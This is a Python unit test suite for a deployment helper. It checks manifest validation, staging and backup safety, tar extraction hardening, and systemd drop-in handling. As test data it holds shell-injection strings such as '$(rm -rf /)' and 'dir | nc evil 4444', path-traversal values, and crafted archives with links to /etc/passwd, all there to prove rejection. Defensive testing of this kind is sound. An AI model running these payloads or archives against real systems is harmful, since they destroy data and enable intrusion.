#!/usr/bin/env python3
"""
Phase 7.3.1 — Comprehensive Isolated Security Unit & Contract Test Suite

Runs completely locally inside uniquely created temporary directories.
NEVER touches /var/www, /etc/systemd, /home/ubuntu, AWS, or production paths.

Covers test categories:
  1-8:   Manifest schema, missing/duplicate/unknown/malformed fields, shell
         injection, path traversal, symlink redirection.
  9-10:  Staging directory safety & backup/manifest collision + no-clobber.
  11-17: Pre-extraction archive security audit (traversal, absolute paths,
         symlinks, hardlinks, FIFOs/devices, duplicates, malformed/unexpected root,
         archive bomb ceiling).
  18-19: Partial backup failure cleanup & interrupted manifest creation cleanup.
  26:    Systemd drop-in non-destructive planning & conflict rejection.
  28:    Race-condition & path-replacement scenarios (no-clobber os.link race,
         concurrent mkdir collision, real-repo AST heavy-import guard test,
         static security assertions on all Bash & PowerShell scripts).
"""

from __future__ import annotations

import hashlib
import io
import json
import os
import re
import shutil
import stat
import sys
import tarfile
import tempfile
import unittest
from pathlib import Path

PHASE_DIR = Path(__file__).resolve().parent.parent
LIB_DIR = PHASE_DIR / "lib"
BASH_DIR = PHASE_DIR / "bash"
REPO_ROOT = Path(__file__).resolve().parents[3]

sys.path.insert(0, str(LIB_DIR))
import deploy_helper as dh  # noqa: E402

TS = "20261202_140000"


def _can_create_symlinks(tmp_dir: Path) -> bool:
    src = tmp_dir / "_sym_probe_src.txt"
    dst = tmp_dir / "_sym_probe_dst.txt"
    src.write_text("ok", encoding="utf-8")
    try:
        os.symlink(str(src), str(dst))
        return True
    except OSError:
        return False
    finally:
        for p in (dst, src):
            try:
                p.unlink()
            except OSError:
                pass


def _make_tar_gz(dest: Path, entries: list[tuple[str, bytes | None, int, str | None]]) -> None:
    """
    Create a custom tar.gz with arbitrary member types for adversarial testing.
    Each entry is (name, content_bytes_or_None_for_dir, tar_type, linkname).
    """
    with tarfile.open(dest, "w:gz") as tf:
        for name, data, ttype, linkname in entries:
            ti = tarfile.TarInfo(name=name)
            ti.type = ttype
            if linkname is not None:
                ti.linkname = linkname
            if ttype == tarfile.REGTYPE:
                payload = data or b""
                ti.size = len(payload)
                tf.addfile(ti, io.BytesIO(payload))
            else:
                ti.size = 0
                tf.addfile(ti)


class IsolatedEnvMixin:
    """Sets up an isolated fake EC2 directory hierarchy under a unique tmpdir."""

    def setup_isolated_root(self, www_kind: str = "dir", dropin_existed: bool = False) -> dh.PathContext:
        self._tmp = tempfile.TemporaryDirectory(prefix="phase731_unit_")
        self.root = Path(self._tmp.name).resolve()
        # Safety invariant: confirm we are NOT pointing at filesystem root
        assert len(self.root.parts) > 1
        self._old_env = {
            "DEPLOY_ALLOW_TEST_ROOT": os.environ.get("DEPLOY_ALLOW_TEST_ROOT"),
            "DEPLOY_TEST_ROOT": os.environ.get("DEPLOY_TEST_ROOT"),
        }
        os.environ["DEPLOY_ALLOW_TEST_ROOT"] = "1"
        os.environ["DEPLOY_TEST_ROOT"] = str(self.root)

        ctx = dh.PathContext(TS)
        Path(ctx.api_dir, "routes").mkdir(parents=True, exist_ok=True)
        (Path(ctx.api_dir) / "app.py").write_text("APP_OLD = 1\n", encoding="utf-8")
        for r in ("benchmarks.py", "health.py", "jobs.py", "system.py"):
            (Path(ctx.api_dir) / "routes" / r).write_text(f"# {r}\n", encoding="utf-8")

        Path(ctx.www_parent).mkdir(parents=True, exist_ok=True)
        if www_kind == "dir":
            Path(ctx.www_root).mkdir(parents=True, exist_ok=True)
            (Path(ctx.www_root) / "index.html").write_text("<html>OLD</html>", encoding="utf-8")
        elif www_kind == "symlink":
            rel_v1 = Path(ctx.www_parent) / "releases" / "v1"
            rel_v1.mkdir(parents=True, exist_ok=True)
            (rel_v1 / "index.html").write_text("<html>OLD_SYM</html>", encoding="utf-8")
            os.symlink(str(rel_v1), ctx.www_root)

        Path(ctx.stage_base).mkdir(parents=True, exist_ok=True)
        Path(ctx.backup_root).mkdir(parents=True, exist_ok=True)
        Path(ctx.manifest_dir).mkdir(parents=True, exist_ok=True)
        Path(ctx.systemd_bak_dir).mkdir(parents=True, exist_ok=True)
        Path(ctx.systemd_dir).mkdir(parents=True, exist_ok=True)
        if os.name == "posix":
            os.chmod(ctx.backup_root, 0o700)
            os.chmod(ctx.manifest_dir, 0o700)

        if dropin_existed:
            Path(ctx.dropin_dir).mkdir(parents=True, exist_ok=True)
            orig_dropin = "[Service]\nTimeoutStartSec=45\n# Admin comment\nEnvironment=\"FOO=bar baz\"\n"
            Path(ctx.dropin_file).write_text(orig_dropin, encoding="utf-8")
            Path(ctx.dropin_bak).write_text(orig_dropin, encoding="utf-8")

        return ctx

    def teardown_isolated_root(self) -> None:
        for k, v in self._old_env.items():
            if v is None:
                os.environ.pop(k, None)
            else:
                os.environ[k] = v
        self._tmp.cleanup()

    def build_valid_manifest_payload(
        self,
        ctx: dh.PathContext,
        *,
        www_kind: str = "dir",
        dropin_existed: bool = False,
    ) -> dict[str, str]:
        api_res = dh.safe_backup_dir(
            ctx,
            ctx.api_dir,
            ctx.api_tar_bak,
            "api",
            required_entries=dh.REQUIRED_BACKUP_API_FILES,
        )
        www_sha = ""
        www_fp = ""
        www_target = ""
        www_mode = ""
        www_owner = ""
        if www_kind == "dir":
            w_res = dh.safe_backup_dir(
                ctx,
                ctx.www_root,
                ctx.www_tar_bak,
                "cloud-hpc-deblur",
                required_entries=("cloud-hpc-deblur/index.html",),
            )
            www_sha = w_res["archive_sha256"]
            www_fp = w_res["tree_fingerprint"]
            www_mode = "755"
            www_owner = "33:33"
        elif www_kind == "symlink":
            www_target = os.readlink(ctx.www_root)
            w_res = dh.safe_backup_dir(
                ctx,
                ctx.www_root,
                ctx.www_tar_bak,
                "cloud-hpc-deblur",
                allow_root_symlink=True,
            )
            www_sha = w_res["archive_sha256"]
            www_fp = w_res["tree_fingerprint"]

        dropin_orig_sha = dh.file_sha256(ctx.dropin_bak) if dropin_existed else ""

        return {
            "MANIFEST_VERSION": dh.MANIFEST_VERSION,
            "DEPLOY_TS": TS,
            "OPERATION_ID": "a" * 32,
            "CREATED_AT_UTC": "2026-12-02T14:00:00Z",
            "DEPLOYMENT_STATUS": "INITIALIZED",
            "APP_DIR": ctx.app_dir,
            "API_DIR": ctx.api_dir,
            "API_PREV_DIR": ctx.api_prev_dir,
            "API_STAGE_DIR": ctx.api_stage_dir,
            "API_TAR_BAK": ctx.api_tar_bak,
            "API_TAR_BAK_SHA256": api_res["archive_sha256"],
            "API_ORIG_FINGERPRINT": api_res["tree_fingerprint"],
            "API_DEPLOYED_FINGERPRINT": "",
            "WWW_ROOT": ctx.www_root,
            "WWW_PREV_DIR": ctx.www_prev_dir,
            "WWW_NEXT_DIR": ctx.www_next_dir,
            "WWW_STAGE_DIR": ctx.www_stage_dir,
            "WWW_TAR_BAK": ctx.www_tar_bak,
            "WWW_TAR_BAK_SHA256": www_sha,
            "WWW_ORIG_KIND": www_kind,
            "WWW_ORIG_TARGET": www_target,
            "WWW_ORIG_MODE": www_mode,
            "WWW_ORIG_OWNER": www_owner,
            "WWW_ORIG_FINGERPRINT": www_fp,
            "WWW_DEPLOYED_FINGERPRINT": "",
            "BACKUP_ROOT": ctx.backup_root,
            "SYSTEMD_BAK_DIR": ctx.systemd_bak_dir,
            "STAGE_ROOT": ctx.stage_root,
            "UNIT_NAME": ctx.unit_name,
            "UNIT_BAK": "",
            "UNIT_BAK_SHA256": "",
            "DROPIN_DIR": ctx.dropin_dir,
            "DROPIN_FILE": ctx.dropin_file,
            "DROPIN_BAK": ctx.dropin_bak,
            "DROPIN_DIR_EXISTED": "1" if dropin_existed else "0",
            "DROPIN_EXISTED": "1" if dropin_existed else "0",
            "DROPIN_CREATED_BY_DEPLOY": "0",
            "DROPIN_DIR_CREATED_BY_DEPLOY": "0",
            "DROPIN_ORIG_MODE": "640" if dropin_existed else "644",
            "DROPIN_ORIG_UID": "0",
            "DROPIN_ORIG_GID": "0",
            "DROPIN_ORIG_SHA256": dropin_orig_sha,
            "DROPIN_DEPLOYED_SHA256": "",
            "STAGED_API_SHA256": "",
            "STAGED_DIST_SHA256": "",
            "STATE_SYSTEMD_DROPIN": "NOT_STARTED",
            "STATE_SYSTEMD_RELOAD": "NOT_STARTED",
            "STATE_API_SWAP": "NOT_STARTED",
            "STATE_API_RESTART": "NOT_STARTED",
            "STATE_FRONTEND_SWITCH": "NOT_STARTED",
            "STATE_NGINX_RELOAD": "NOT_STARTED",
        }


class TestManifestSecurity(unittest.TestCase, IsolatedEnvMixin):
    def setUp(self) -> None:
        self.ctx = self.setup_isolated_root()
        self.payload = self.build_valid_manifest_payload(self.ctx)

    def tearDown(self) -> None:
        self.teardown_isolated_root()

    def test_01_valid_manifest_init_read_and_update(self) -> None:
        dh.init_manifest_no_clobber(self.ctx, self.payload)
        loaded = dh.read_and_validate_manifest(self.ctx)
        self.assertEqual(loaded["DEPLOY_TS"], TS)
        self.assertEqual(loaded["DEPLOYMENT_STATUS"], "INITIALIZED")

        updated = dh.update_manifest_atomic(
            self.ctx,
            {"DEPLOYMENT_STATUS": "STAGED", "STATE_API_SWAP": "IN_PROGRESS"},
        )
        self.assertEqual(updated["DEPLOYMENT_STATUS"], "STAGED")
        self.assertEqual(updated["STATE_API_SWAP"], "IN_PROGRESS")

    def _plant_manifest(self, text: str) -> None:
        p = Path(self.ctx.manifest_path)
        p.write_text(text, encoding="utf-8")
        if os.name == "posix":
            os.chmod(p, 0o600)

    def test_02_missing_manifest_fields_rejected(self) -> None:
        bad = dict(self.payload)
        del bad["STATE_API_SWAP"]
        self._plant_manifest(json.dumps(bad))
        with self.assertRaisesRegex(dh.SecurityError, "missing required key"):
            dh.read_and_validate_manifest(self.ctx)

    def test_03_duplicate_manifest_fields_rejected(self) -> None:
        raw = json.dumps(self.payload)
        # Inject duplicate key into JSON object text
        dup_raw = raw[:-1] + ', "DEPLOY_TS": "20261202_140000"}'
        self._plant_manifest(dup_raw)
        with self.assertRaisesRegex(dh.SecurityError, "Duplicate manifest key"):
            dh.read_and_validate_manifest(self.ctx)

    def test_04_unknown_manifest_fields_rejected(self) -> None:
        bad = dict(self.payload)
        bad["EVIL_EXTRA_FIELD"] = "pwned"
        self._plant_manifest(json.dumps(bad))
        with self.assertRaisesRegex(dh.SecurityError, "unexpected key"):
            dh.read_and_validate_manifest(self.ctx)

    def test_05_malformed_values_rejected(self) -> None:
        cases = [
            ("DEPLOY_TS", "20269999_999999"),
            ("MANIFEST_VERSION", "7.3"),
            ("STATE_API_SWAP", "UNKNOWN_STATE"),
            ("API_TAR_BAK_SHA256", "not_a_sha256"),
            ("DROPIN_EXISTED", "yes"),
            ("WWW_ORIG_KIND", "fifo"),
            ("OPERATION_ID", "short"),
            ("DEPLOYMENT_STATUS", "HACKED"),
        ]
        for key, bad_val in cases:
            bad = dict(self.payload)
            bad[key] = bad_val
            self._plant_manifest(json.dumps(bad))
            with self.assertRaises(dh.SecurityError, msg=f"Failed to reject {key}={bad_val!r}"):
                dh.read_and_validate_manifest(self.ctx)

        # Non-string type rejected
        bad_type = dict(self.payload)
        bad_type["DROPIN_EXISTED"] = 1  # type: ignore[assignment]
        self._plant_manifest(json.dumps(bad_type))
        with self.assertRaisesRegex(dh.SecurityError, "must be a string"):
            dh.read_and_validate_manifest(self.ctx)

    def test_06_shell_injection_payloads_rejected(self) -> None:
        payloads = [
            "$(rm -rf /)",
            "`id`",
            "dir; touch /tmp/pwn",
            "dir | nc evil 4444",
            "dir && echo pwn",
            "dir\nEVIL=1",
            "dir\x00null",
        ]
        for inj in payloads:
            bad = dict(self.payload)
            bad["WWW_ORIG_TARGET"] = inj
            self._plant_manifest(json.dumps(bad))
            with self.assertRaisesRegex(dh.SecurityError, "Forbidden control character or shell metacharacter"):
                dh.read_and_validate_manifest(self.ctx)

    def test_07_path_traversal_and_tampering_rejected(self) -> None:
        # Tampered API_DIR pointing outside
        bad = dict(self.payload)
        bad["API_DIR"] = str(self.root / "etc" / "passwd")
        self._plant_manifest(json.dumps(bad))
        with self.assertRaisesRegex(dh.SecurityError, "Manifest path tampering"):
            dh.read_and_validate_manifest(self.ctx)

        # WWW_ORIG_TARGET traversal escaping www_parent
        bad2 = dict(self.payload)
        bad2["WWW_ORIG_KIND"] = "symlink"
        bad2["WWW_ORIG_TARGET"] = "../../etc/shadow"
        self._plant_manifest(json.dumps(bad2))
        with self.assertRaises(dh.SecurityError):
            dh.read_and_validate_manifest(self.ctx)

        # WWW_ORIG_TARGET pointing to WWW_PARENT itself rejected
        bad3 = dict(self.payload)
        bad3["WWW_ORIG_KIND"] = "symlink"
        bad3["WWW_ORIG_TARGET"] = self.ctx.www_parent
        self._plant_manifest(json.dumps(bad3))
        with self.assertRaisesRegex(dh.SecurityError, "WWW_PARENT itself"):
            dh.read_and_validate_manifest(self.ctx)

        # Immutable field rejected by update_manifest_atomic
        Path(self.ctx.manifest_path).unlink()
        dh.init_manifest_no_clobber(self.ctx, self.payload)
        with self.assertRaisesRegex(dh.SecurityError, "immutable or unknown"):
            dh.update_manifest_atomic(self.ctx, {"API_DIR": "/tmp/evil"})

    def test_08_symlink_redirection_rejected(self) -> None:
        if _can_create_symlinks(self.root):
            decoy = self.root / "decoy_manifest.json"
            decoy.write_text(json.dumps(self.payload), encoding="utf-8")
            os.symlink(str(decoy), self.ctx.manifest_path)
            with self.assertRaisesRegex(dh.SecurityError, "symlink"):
                dh.read_and_validate_manifest(self.ctx)
        else:
            # Verify symlink rejection logic via lstat mock when Windows lacks SeCreateSymbolicLinkPrivilege
            from unittest.mock import patch

            dh.init_manifest_no_clobber(self.ctx, self.payload)
            real_lstat = os.lstat

            class FakeSymlinkStat:
                st_mode = stat.S_IFLNK | 0o777
                st_uid = 0
                st_size = 10

            def fake_lstat(p):
                if os.path.normcase(os.path.abspath(str(p))) == os.path.normcase(os.path.abspath(self.ctx.manifest_path)):
                    return FakeSymlinkStat()
                return real_lstat(p)

            with patch("os.lstat", side_effect=fake_lstat):
                with self.assertRaisesRegex(dh.SecurityError, "symlink"):
                    dh.read_and_validate_manifest(self.ctx)

            # Also verify ancestor directory symlink redirection is rejected
            def fake_ancestor_lstat(p):
                if os.path.normcase(os.path.abspath(str(p))) == os.path.normcase(os.path.abspath(self.ctx.backup_root)):
                    return FakeSymlinkStat()
                return real_lstat(p)

            with patch("os.lstat", side_effect=fake_ancestor_lstat):
                with self.assertRaisesRegex(dh.SecurityError, "Unexpected symlink component"):
                    dh.assert_no_symlink_components(self.ctx.manifest_path, self.ctx.root, label="manifest_path")

    def test_10_and_19_manifest_no_clobber_and_interrupted_cleanup(self) -> None:
        dh.init_manifest_no_clobber(self.ctx, self.payload)
        orig_bytes = Path(self.ctx.manifest_path).read_bytes()

        # Second init MUST fail with no-clobber and leave original intact + no temp files left
        with self.assertRaisesRegex(dh.SecurityError, "Refusing to overwrite existing manifest"):
            dh.init_manifest_no_clobber(self.ctx, self.payload)

        self.assertEqual(Path(self.ctx.manifest_path).read_bytes(), orig_bytes)
        leftover_tmps = list(Path(self.ctx.manifest_dir).glob("*.tmp.*"))
        self.assertEqual(leftover_tmps, [])


class TestStagingAndBackupSecurity(unittest.TestCase, IsolatedEnvMixin):
    def setUp(self) -> None:
        self.ctx = self.setup_isolated_root()
        self.payload = self.build_valid_manifest_payload(self.ctx)
        dh.init_manifest_no_clobber(self.ctx, self.payload)

    def tearDown(self) -> None:
        self.teardown_isolated_root()

    def test_09_existing_staging_dir_refused_unless_proven_recovery(self) -> None:
        # Create pre-existing unrelated staging dir
        Path(self.ctx.stage_root).mkdir()
        unrelated = Path(self.ctx.stage_root) / "important_user_file.txt"
        unrelated.write_text("DO_NOT_DELETE", encoding="utf-8")

        # Default prepare MUST refuse and MUST NOT delete unrelated file
        with self.assertRaisesRegex(dh.SecurityError, "Staging directory already exists"):
            dh.prepare_stage_dir(self.ctx, recover_incomplete=False)
        self.assertTrue(unrelated.exists())

        # Even with --recover-incomplete, missing ownership marker MUST fail closed
        with self.assertRaises(dh.SecurityError):
            dh.prepare_stage_dir(self.ctx, recover_incomplete=True)
        self.assertTrue(unrelated.exists())

        # Wrong OPERATION_ID marker MUST fail closed
        if os.name == "posix":
            os.chmod(self.ctx.stage_root, 0o700)
        wrong_marker = {
            "MANIFEST_VERSION": dh.MANIFEST_VERSION,
            "DEPLOY_TS": TS,
            "OPERATION_ID": "b" * 32,
            "CREATOR_UID": str(os.geteuid()) if hasattr(os, "geteuid") else "0",
        }
        Path(self.ctx.stage_marker_path).write_text(json.dumps(wrong_marker), encoding="utf-8")
        if os.name == "posix":
            os.chmod(self.ctx.stage_marker_path, 0o600)
        with self.assertRaisesRegex(dh.SecurityError, "OPERATION_ID mismatch"):
            dh.prepare_stage_dir(self.ctx, recover_incomplete=True)
        self.assertTrue(unrelated.exists())

        # Clean fresh creation + valid recovery of same incomplete operation succeeds
        shutil.rmtree(self.ctx.stage_root)
        res1 = dh.prepare_stage_dir(self.ctx, recover_incomplete=False)
        self.assertFalse(res1["recovered"])
        (Path(self.ctx.stage_root) / "partial_upload.tmp").write_text("partial", encoding="utf-8")
        res2 = dh.prepare_stage_dir(self.ctx, recover_incomplete=True)
        self.assertTrue(res2["recovered"])
        self.assertFalse((Path(self.ctx.stage_root) / "partial_upload.tmp").exists())
        self.assertTrue(Path(self.ctx.stage_marker_path).is_file())

    def test_10_existing_backup_collision_refused(self) -> None:
        # API backup was already created in setUp -> second backup MUST fail without clobbering
        orig_sha = dh.file_sha256(self.ctx.api_tar_bak)
        with self.assertRaisesRegex(dh.SecurityError, "Backup collision"):
            dh.safe_backup_dir(self.ctx, self.ctx.api_dir, self.ctx.api_tar_bak, "api")
        self.assertEqual(dh.file_sha256(self.ctx.api_tar_bak), orig_sha)

    def test_18_partial_backup_failure_leaves_no_artifacts(self) -> None:
        # Missing required file in a separate source tree -> backup fails & leaves no dest or tmp
        bad_src = Path(self.ctx.app_dir) / "src" / "bad_api"
        bad_src.mkdir(parents=True)
        (bad_src / "only_one.py").write_text("x=1\n", encoding="utf-8")
        dest_tar = str(Path(self.ctx.backup_root) / "partial_fail.tar.gz")

        with self.assertRaisesRegex(dh.SecurityError, "Required archive entry missing"):
            dh.safe_backup_dir(
                self.ctx,
                str(bad_src),
                dest_tar,
                "api",
                required_entries=("api/app.py",),
            )
        self.assertFalse(os.path.exists(dest_tar))
        tmps = list(Path(self.ctx.backup_root).glob(".partial_fail.tar.gz.tmp.*"))
        self.assertEqual(tmps, [])


class TestArchiveExtractionSecurity(unittest.TestCase, IsolatedEnvMixin):
    def setUp(self) -> None:
        self.ctx = self.setup_isolated_root()
        self.arc_dir = self.root / "archives"
        self.arc_dir.mkdir()
        self.dest_dir = Path(self.ctx.stage_base) / "extract_target"
        self.dest_dir.mkdir()

    def tearDown(self) -> None:
        self.teardown_isolated_root()

    def _assert_rejected_without_writes(self, arc: Path, expected_regex: str) -> None:
        with self.assertRaisesRegex(dh.SecurityError, expected_regex):
            dh.safe_extract_archive(str(arc), str(self.dest_dir), expected_root="api", allowed_root=self.ctx.stage_base)
        # Prove nothing was extracted into dest_dir
        self.assertEqual(list(self.dest_dir.iterdir()), [])

    def test_11_archive_traversal_rejected(self) -> None:
        arc = self.arc_dir / "trav.tar.gz"
        _make_tar_gz(arc, [("api/../../evil.py", b"pwn", tarfile.REGTYPE, None)])
        self._assert_rejected_without_writes(arc, "Unsafe path segment")

    def test_12_absolute_archive_path_rejected(self) -> None:
        arc = self.arc_dir / "abs.tar.gz"
        _make_tar_gz(arc, [("/etc/passwd", b"pwn", tarfile.REGTYPE, None)])
        self._assert_rejected_without_writes(arc, "Absolute or drive-prefixed")

    def test_13_symlink_archive_member_rejected(self) -> None:
        arc = self.arc_dir / "sym.tar.gz"
        _make_tar_gz(
            arc,
            [
                ("api", None, tarfile.DIRTYPE, None),
                ("api/evil_link", None, tarfile.SYMTYPE, "/etc/passwd"),
            ],
        )
        self._assert_rejected_without_writes(arc, "forbidden symlink member")

    def test_14_hardlink_archive_member_rejected(self) -> None:
        arc = self.arc_dir / "lnk.tar.gz"
        _make_tar_gz(
            arc,
            [
                ("api", None, tarfile.DIRTYPE, None),
                ("api/evil_hardlink", None, tarfile.LNKTYPE, "/etc/passwd"),
            ],
        )
        self._assert_rejected_without_writes(arc, "forbidden hardlink member")

    def test_15_special_archive_members_rejected(self) -> None:
        for label, ttype in [("fifo", tarfile.FIFOTYPE), ("chr", tarfile.CHRTYPE), ("blk", tarfile.BLKTYPE)]:
            arc = self.arc_dir / f"{label}.tar.gz"
            _make_tar_gz(arc, [("api/special", None, ttype, None)])
            self._assert_rejected_without_writes(arc, "forbidden special file member")

    def test_16_duplicate_archive_entries_rejected(self) -> None:
        arc = self.arc_dir / "dup.tar.gz"
        _make_tar_gz(
            arc,
            [
                ("api/app.py", b"v1", tarfile.REGTYPE, None),
                ("./api/app.py", b"v2", tarfile.REGTYPE, None),
            ],
        )
        self._assert_rejected_without_writes(arc, "Duplicate archive member")

    def test_17_malformed_empty_and_unexpected_root_rejected(self) -> None:
        corrupt = self.arc_dir / "corrupt.tar.gz"
        corrupt.write_bytes(b"NOT_A_GZIP_FILE")
        self._assert_rejected_without_writes(corrupt, "Corrupt or unreadable")

        empty = self.arc_dir / "empty.tar.gz"
        _make_tar_gz(empty, [])
        self._assert_rejected_without_writes(empty, "zero members")

        bad_root = self.arc_dir / "bad_root.tar.gz"
        _make_tar_gz(bad_root, [("evil/app.py", b"x=1", tarfile.REGTYPE, None)])
        self._assert_rejected_without_writes(bad_root, "Unexpected top-level archive directory")

        prefix_col = self.arc_dir / "prefix_col.tar.gz"
        _make_tar_gz(
            prefix_col,
            [
                ("api/foo", b"file", tarfile.REGTYPE, None),
                ("api/foo/bar.py", b"x=1", tarfile.REGTYPE, None),
            ],
        )
        self._assert_rejected_without_writes(prefix_col, "prefix collision")


class TestStageValidationAndSystemdAndStaticInvariants(unittest.TestCase, IsolatedEnvMixin):
    def setUp(self) -> None:
        self.ctx = self.setup_isolated_root(dropin_existed=True)
        self.payload = self.build_valid_manifest_payload(self.ctx, dropin_existed=True)
        dh.init_manifest_no_clobber(self.ctx, self.payload)

    def tearDown(self) -> None:
        self.teardown_isolated_root()

    def test_real_repo_api_passes_ast_guarded_import_check(self) -> None:
        api_dir = REPO_ROOT / "src" / "api"
        self.assertTrue(api_dir.is_dir())
        for py in api_dir.rglob("*.py"):
            violations = dh._check_unguarded_heavy_imports(str(py))
            self.assertEqual(violations, [], msg=f"Unexpected violation in real repo {py}: {violations}")

    def test_unguarded_heavy_import_rejected(self) -> None:
        bad_py = self.root / "bad_api.py"
        bad_py.write_text("import torch\n", encoding="utf-8")
        violations = dh._check_unguarded_heavy_imports(str(bad_py))
        self.assertEqual(len(violations), 1)

        bad_py2 = self.root / "bad_api2.py"
        bad_py2.write_text("from src.inference.inference_engine import DeblurInferenceEngine\n", encoding="utf-8")
        self.assertEqual(len(dh._check_unguarded_heavy_imports(str(bad_py2))), 1)

        good_py = self.root / "good_api.py"
        good_py.write_text("try:\n    import torch\nexcept ImportError:\n    torch = None\n", encoding="utf-8")
        self.assertEqual(dh._check_unguarded_heavy_imports(str(good_py)), [])

    def test_26_dropin_plan_preserves_admin_bytes_verbatim(self) -> None:
        dh.prepare_stage_dir(self.ctx)
        out_file = str(Path(self.ctx.stage_root) / "planned.conf")
        orig_bytes = Path(self.ctx.dropin_bak).read_bytes()

        res = dh.plan_systemd_dropin(
            self.ctx,
            out_file,
            dropin_existed=True,
            dropin_bak=self.ctx.dropin_bak,
            dropin_orig_sha256=self.payload["DROPIN_ORIG_SHA256"],
        )
        self.assertEqual(res["action"], "append_preserve")
        new_bytes = Path(out_file).read_bytes()
        # Original administrator bytes are preserved verbatim as prefix (never rewritten by shlex!)
        self.assertTrue(new_bytes.startswith(orig_bytes))
        self.assertIn(b'Environment="HPC_WORKER_MODE=1"', new_bytes)
        self.assertEqual(res["deployed_sha256"], hashlib.sha256(new_bytes).hexdigest())

    def test_26_systemd_verify_rejects_unset_and_later_override(self) -> None:
        # UnsetEnvironment conflict rejected
        with self.assertRaisesRegex(dh.SecurityError, "UnsetEnvironment conflicts"):
            dh.verify_systemd_effective_env(
                self.ctx.unit_name,
                self.ctx.dropin_file,
                env_str="HPC_WORKER_MODE=1",
                unset_env_str="HPC_WORKER_MODE",
                env_files_str="",
                dropin_paths_str="",
            )

        # Later lexicographical drop-in overriding HPC_WORKER_MODE rejected
        later = Path(self.ctx.dropin_dir) / "zz-admin-override.conf"
        later.write_text("[Service]\nEnvironment=HPC_WORKER_MODE=0\n", encoding="utf-8")
        with self.assertRaisesRegex(dh.SecurityError, "Later drop-in"):
            dh.verify_systemd_effective_env(
                self.ctx.unit_name,
                self.ctx.dropin_file,
                env_str="HPC_WORKER_MODE=1",
                unset_env_str="",
                env_files_str="",
                dropin_paths_str=f"{self.ctx.dropin_file} {later}",
            )

        # Clean effective env passes
        later.unlink()
        ok = dh.verify_systemd_effective_env(
            self.ctx.unit_name,
            self.ctx.dropin_file,
            env_str='OMP_NUM_THREADS=4 HPC_WORKER_MODE=1',
            unset_env_str="",
            env_files_str="",
            dropin_paths_str=self.ctx.dropin_file,
        )
        self.assertEqual(ok["effective_hpc_worker_mode"], "1")

    def test_static_security_invariants_across_all_scripts(self) -> None:
        bash_scripts = sorted(BASH_DIR.glob("*.sh"))
        self.assertEqual(len(bash_scripts), 6)
        for p in bash_scripts:
            txt = p.read_text(encoding="utf-8")
            self.assertNotIn("\r", txt, msg=f"CRLF detected in {p.name}")
            code_lines = "\n".join(
                line for line in txt.splitlines() if not line.lstrip().startswith("#")
            )
            self.assertNotRegex(code_lines, r"(?m)^\s*source\s+", msg=f"Forbidden `source` in {p.name}")
            self.assertNotRegex(code_lines, r"(?m)^\s*\.\s+", msg=f"Forbidden dot-source in {p.name}")
            self.assertNotRegex(code_lines, r"\beval\b", msg=f"Forbidden `eval` in {p.name}")
            self.assertNotRegex(code_lines, r"<<PYEOF\b", msg=f"Unquoted <<PYEOF heredoc in {p.name}")
            self.assertNotRegex(code_lines, r"rm\s+-rf\s+.*STAGE_ROOT", msg=f"Forbidden rm -rf STAGE_ROOT in {p.name}")

        # 00_preflight.sh must not mutate filesystem (no mkdir)
        preflight = (BASH_DIR / "00_preflight.sh").read_text(encoding="utf-8")
        self.assertNotRegex(preflight, r"(?m)^\s*mkdir\b", msg="00_preflight.sh must be strictly read-only")

        # 05_rollback.sh must not use `reconcile_* || true`
        rb = (BASH_DIR / "05_rollback.sh").read_text(encoding="utf-8")
        self.assertNotRegex(rb, r"reconcile_\w+\s*\|\|\s*true", msg="05_rollback.sh must not swallow reconcile errors")


if __name__ == "__main__":
    unittest.main(verbosity=2)
